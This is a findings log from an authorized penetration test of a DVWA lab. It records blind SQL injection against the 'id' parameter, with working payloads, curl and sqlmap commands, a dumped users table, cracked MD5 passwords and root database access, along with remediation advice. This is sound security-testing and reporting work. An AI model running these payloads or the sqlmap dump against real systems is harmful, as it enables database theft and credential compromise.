# Findings Log — DVWA SQL Injection (Blind), Security: Medium

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/
- Scope: owner-authorized lab engagement (owner's own environment)
- Security level: medium
- Date: 2026-08-17
- Methodology: recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Boolean-based blind SQL injection in `id` parameter (POST)
- Phase: vuln-analysis / exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: POST http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/ (param `id`)
- Timestamp: 2026-08-17T13:05:00Z
- Description: At security level MEDIUM the `id` POST parameter (presented to the
  client as a `<select>` dropdown of values 1-5) is passed through
  `mysql_real_escape_string()` but concatenated UNQUOTED into the SQL query
  (`... WHERE user_id = $id`). Because the value is not wrapped in quotes,
  escaping quotes provides no protection: numeric/keyword injection works
  freely. The page answers "User ID exists in the database." (TRUE) or
  "User ID is MISSING from the database." (FALSE) — a clean boolean oracle
  enabling full blind extraction of the database.
- Evidence:
  - Command (from Kali, via Burp proxy [REDACTED_INTERNAL_IP]:8080):
    `curl -sS -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa_sqli.jar -X POST http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/ --data-urlencode "id=<PAYLOAD>" --data-urlencode "Submit=Submit"`
  - Output:
    - id=`1`            -> "User ID exists in the database."      (baseline TRUE)
    - id=`6`            -> "User ID is MISSING from the database." (baseline FALSE)
    - id=`1 AND 1=1`    -> "User ID exists in the database."      (injected TRUE)
    - id=`1 AND 1=2`    -> "User ID is MISSING from the database." (injected FALSE)
    - id=`1' AND '1'='1`-> oracle string absent (query error: escaping breaks
      syntax, confirming quote-escaping defence + unquoted numeric context)
  - Full request/response transcripts are in Burp proxy history (all traffic
    routed via [REDACTED_INTERNAL_IP]:8080 per rule 5).
- Impact: unauthenticated-quality data exfiltration by any authenticated DVWA
  user: full read of the MySQL database (schema, tables, credentials) via
  boolean inference; potential escalation (time-based, file read under
  FILE privilege) depending on DB grants.
- Remediation: use parameterized queries / prepared statements
  (PDO or mysqli prepared statements) for ALL values; never concatenate
  client input into SQL. Cast the id to int as defence-in-depth.

### F-001 step-by-step reproduction

1. Log in to DVWA (admin/password) and set Security Level = medium.
2. Open Vulnerability: SQL Injection (Blind). Note the `id` input is a
   `<select>` dropdown limited to 1-5 — a client-side-only restriction:

![F-001 vulnerable form at security level medium](evidence/2026-08-17_F-001_form.png)

3. Intercept/tamper the POST (or edit the DOM) so the body becomes
   `id=1 AND 1=2&Submit=Submit`. Payload staged in the form:

![F-001 FALSE payload staged in the id field](evidence/2026-08-17_F-001_payload_false.png)

4. Submit. The injected condition is FALSE, so the query returns no row and
   the page answers "User ID is MISSING from the database.":

![F-001 FALSE oracle response](evidence/2026-08-17_F-001_result_false.png)

5. Repeat with `id=1 AND 1=1&Submit=Submit`:

![F-001 TRUE payload staged in the id field](evidence/2026-08-17_F-001_payload_true.png)

6. Submit. The injected condition is TRUE, the row is returned and the page
   answers "User ID exists in the database." — the boolean oracle:

![F-001 TRUE oracle response](evidence/2026-08-17_F-001_result_true.png)

7. Iterate inference payloads of the form
   `1 AND ASCII(SUBSTRING(<expr>,<pos>,1))=<c>` (quote-free, since
   mysql_real_escape_string mangles quotes) to extract any SQL expression
   byte-by-byte — see F-002 for full extraction.

Equivalent curl (from Kali, through the Burp proxy):
`curl -sS -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa_sqli.jar -X POST http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/ --data-urlencode "id=1 AND 1=1" --data-urlencode "Submit=Submit"`

### F-001 successful payloads (verbatim request parameters)

All sent as `POST /dvwa/vulnerabilities/sqli_blind/ HTTP/1.1` with
`Content-Type: application/x-www-form-urlencoded`,
`Cookie: security=medium; PHPSESSID=2ucsui7lha4ah1fpg378oepg61`,
body params `id=<payload>&Submit=Submit`:

| # | `id` parameter value (decoded) | Oracle response |
|---|--------------------------------|-----------------|
| 1 | `1 AND 1=1` | `User ID exists in the database.` (TRUE) |
| 2 | `1 AND 1=2` | `User ID is MISSING from the database.` (FALSE) |

Verbatim HTTP request+response transcripts (headers + oracle line):
[evidence/successful_payloads_http.txt](evidence/successful_payloads_http.txt)

Evidence note: browser screenshots were captured via the rule-3a headless-browser
exception from the host; this visual-evidence traffic did not transit the Burp
proxy (harness Chrome is not proxied). All attack traffic (steps via curl/sqlmap)
was executed from Kali through the proxy and is fully recorded in proxy history.

### F-001 vulnerable code

```php
if( isset( $_POST[ 'Submit' ]  ) ) {
    $id = $_POST[ 'id' ];
    $id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"],  $id );
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query );
    ...
    if ($exists) {
        $html .= '<pre>User ID exists in the database.</pre>';
    } else {
        $html .= '<pre>User ID is MISSING from the database.</pre>';
    }
}
```

### F-001 why it is vulnerable

`mysqli_real_escape_string()` only escapes quote/meta characters; it does not
make a value safe when the application later concatenates it into an UNQUOTED
numeric SQL context. That lets quote-free payloads like `1 AND 1=2` execute as
SQL expressions, while the TRUE/FALSE body text provides the oracle.

### F-001 file/path reference

`D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\medium.php` (lines 3-15, 45-50)

## F-002 — Full database exfiltration via the blind oracle (credentials captured)
- Phase: exploitation
- Status: confirmed
- Severity: critical
- Target/endpoint: POST /dvwa/vulnerabilities/sqli_blind/ (param `id`) ->
  database `dvwa`, table `users`
- Timestamp: 2026-08-17T13:20:00Z
- Description: The F-001 boolean oracle was used to fully enumerate the
  backend. Manual quote-free extraction (required because
  `mysql_real_escape_string` mangles quotes; hex/ASCII() arithmetic used
  instead) recovered `DATABASE()` = `dvwa` and `@@version` =
  `10.4.32-MariaDB`. sqlmap then dumped the complete `dvwa.users` table
  (5 rows) purely through boolean inference.
- Evidence:
  - Manual (Kali, via Burp proxy): payloads of the form
    `id=1 AND ASCII(SUBSTRING(DATABASE(),<pos>,1))=<c>` returned
    "User ID exists" for the correct byte. Result: DATABASE()=dvwa (4
    chars: 100,118,119,97), @@version=10.4.32-MariaDB (15 chars).
    Raw log: /tmp/blind_extract.log on Kali.
  - sqlmap (Kali, via Burp proxy [REDACTED_INTERNAL_IP]:8080, detached):
    `sqlmap -u "http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/"
     --data="id=1&Submit=Submit"
     --cookie="PHPSESSID=2ucsui7lha4ah1fpg378oepg61; security=medium"
     --proxy=http://[REDACTED_INTERNAL_IP]:8080 -p id --dbms=mysql --technique=B
     --batch --level=3 --risk=1 -D dvwa -T users --dump`
  - Dumped rows (verbatim): [evidence/sqlmap_users_dump.csv](evidence/sqlmap_users_dump.csv)
    - admin  : 5f4dcc3b5aa765d61d8327deb882cf99
    - smithy : 5f4dcc3b5aa765d61d8327deb882cf99
    - 1337   : 8d3533d75ae2c3966d7e0d4fcc69216b
    - pablo  : 0d107d09f5bbe40cade3de5c71e9e9b7
  - Every inference request/response is recorded in Burp proxy history.

### F-002 successful extraction payloads (verbatim request parameters)

Same request shape as F-001 (`POST /dvwa/vulnerabilities/sqli_blind/`,
body `id=<payload>&Submit=Submit`). Successful (TRUE-returning) inference
payloads, re-verified 2026-08-17T13:19Z with verbatim HTTP transcripts in
[evidence/successful_payloads_http.txt](evidence/successful_payloads_http.txt):

| # | `id` parameter value (decoded) | Oracle | Recovered fact |
|---|--------------------------------|--------|----------------|
| 1 | `1 AND LENGTH(DATABASE())=4` | exists | DATABASE() is 4 chars |
| 2 | `1 AND ASCII(SUBSTRING(DATABASE(),1,1))=100` | exists | char 1 = 'd' |
| 3 | `1 AND ASCII(SUBSTRING(DATABASE(),2,1))=118` | exists | char 2 = 'v' |
| 4 | `1 AND ASCII(SUBSTRING(DATABASE(),3,1))=119` | exists | char 3 = 'w' |
| 5 | `1 AND ASCII(SUBSTRING(DATABASE(),4,1))=97` | exists | char 4 = 'a' -> DATABASE()='dvwa' |
| 6 | `1 AND LENGTH(@@version)=15` | exists | @@version is 15 chars |
| 7 | `1 AND ASCII(SUBSTRING(@@version,1,1))=49` | exists | char 1 = '1' (of '10.4.32-MariaDB') |

(All remaining @@version bytes were recovered the same way; sqlmap then
extended the technique to the full dvwa.users dump.)
- Vulnerable code:

  ```php
  $query  = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
  ```

  ```php
  $_DVWA[ 'db_user' ]     = getenv('DB_USER') ?: 'root';
  ```
- Why it is vulnerable: the exfiltration itself is possible because the medium
  SQLi sink still evaluates the attacker-controlled numeric expression as SQL.
  The impact is amplified because the app is configured to connect as `root`, so
  the blind oracle can read beyond the minimum data needed for the feature.
- File/path reference:
  `D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\medium.php` (line 13); `D:\xampp\htdocs\dvwa\config\config.inc.php` (line 20)
- Impact: complete compromise of application credentials, including the
  `admin` account hash; full read access to the `dvwa` schema. Combined
  with F-003 this yields plaintext credentials for all users.
- Remediation: fix the root cause per F-001 (prepared statements).
  Additionally: least-privilege DB account (the web user should not be
  able to read arbitrary schemas), and WAF/monitoring for inference
  patterns (hundreds of near-identical POSTs are trivially detectable).

## F-003 — Unsalted MD5 password storage
- Phase: post-exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: dvwa.users.password column (exposed via F-002)
- Timestamp: 2026-08-17T13:25:00Z
- Description: Passwords are stored as unsalted MD5. All three distinct
  hashes recovered in F-002 were cracked instantly against a 10-word
  dictionary on the Kali host.
- Evidence:
  - Command: python3 hashlib MD5 comparison against small wordlist (Kali)
  - Output:
    - admin+smithy: 5f4dcc3b5aa765d61d8327deb882cf99 = MD5('password')
    - 1337:         8d3533d75ae2c3966d7e0d4fcc69216b = MD5('charley')
    - pablo:        0d107d09f5bbe40cade3de5c71e9e9b7 = MD5('letmein')
- Vulnerable code:

  ```php
  $pass = $_POST[ 'password' ];
  ...
  $pass = md5( $pass );
  ...
  $query  = "SELECT * FROM `users` WHERE user='$user' AND password='$pass';";
  ```

  ```php
  $create_tb = "CREATE TABLE users (user_id int(6), ..., password varchar(32), ...)";
  $insert = "INSERT INTO users VALUES
      ('1','admin','admin','admin',MD5('password'), ...),
      ...
      ('5','Bob','Smith','smithy',MD5('password'), ...);";
  ```
- Why it is vulnerable: DVWA hashes passwords with unsalted MD5 during login and
  seeds the users table with MD5-hashed defaults in a 32-character password
  column. MD5 is fast and unsalted, so once the table is exposed the hashes are
  crackable almost instantly.
- File/path reference:
  `D:\xampp\htdocs\dvwa\login.php` (lines 24-27, 39-40); `D:\xampp\htdocs\dvwa\dvwa\includes\DBMS\MySQL.php` (lines 42-59)
- Impact: any disclosure of the users table (as in F-002) immediately
  yields usable plaintext credentials; MD5 rainbow tables make this
  true even for stronger passwords.
- Remediation: migrate to `password_hash()` (bcrypt/argon2id) with per-user
  salts; force password reset on migration.

## F-004 — Application connects to the database as root
- Phase: post-exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: dvwa MariaDB session user (observed via F-001 oracle)
- Timestamp: 2026-08-17T14:10:00Z
- Description: CURRENT_USER() extracted via MANUAL binary-search boolean
  inference (sqlmap-style ORD/MID bisection, quote-free, no sqlmap) is
  `[REDACTED_DB_HOST_CONTEXT]`. The web application talks to MariaDB as the root
  database superuser.
- Evidence:
  - Payload family (verbatim, POST body `id=<payload>&Submit=Submit`):
    `1 AND ORD(MID(IFNULL(CAST(CURRENT_USER() AS CHAR),0x20),<pos>,1))><mid>`
    bisected per byte; length via `1 AND CHAR_LENGTH(CURRENT_USER())><mid>`.
  - Result: 14 bytes -> 114,111,111,116,64,108,111,99,97,108,104,111,115,116
    = "[REDACTED_DB_HOST_CONTEXT]" (120 requests total; Kali log
    /tmp/manual_blind_user2.log). All requests in Burp proxy history.
- Vulnerable code:

  ```php
  # If you are using MariaDB then you cannot use root, you must use create a dedicated DVWA user.
  $_DVWA[ 'db_user' ]     = getenv('DB_USER') ?: 'root';
  $_DVWA[ 'db_password' ] = getenv('DB_PASSWORD') ?: '';
  ```
- Why it is vulnerable: DVWA's own config defaults the application database user
  to `root`, despite the warning comment above it. That means any successful SQL
  injection runs with database-superuser privileges instead of a constrained app
  account.
- File/path reference:
  `D:\xampp\htdocs\dvwa\config\config.inc.php` (lines 15-21)
- Impact: every SQLi against this app executes with full DB superuser
  rights: read/write ALL schemas, and likely FILE privilege (LOAD_FILE /
  INTO OUTFILE) enabling host file read and web-shell write. Turns any
  SQLi from data-theft into potential host compromise.
- Remediation: dedicated least-privilege DB account for the app (SELECT/
  INSERT/UPDATE on the dvwa schema only, no FILE, no SUPER, no grant).


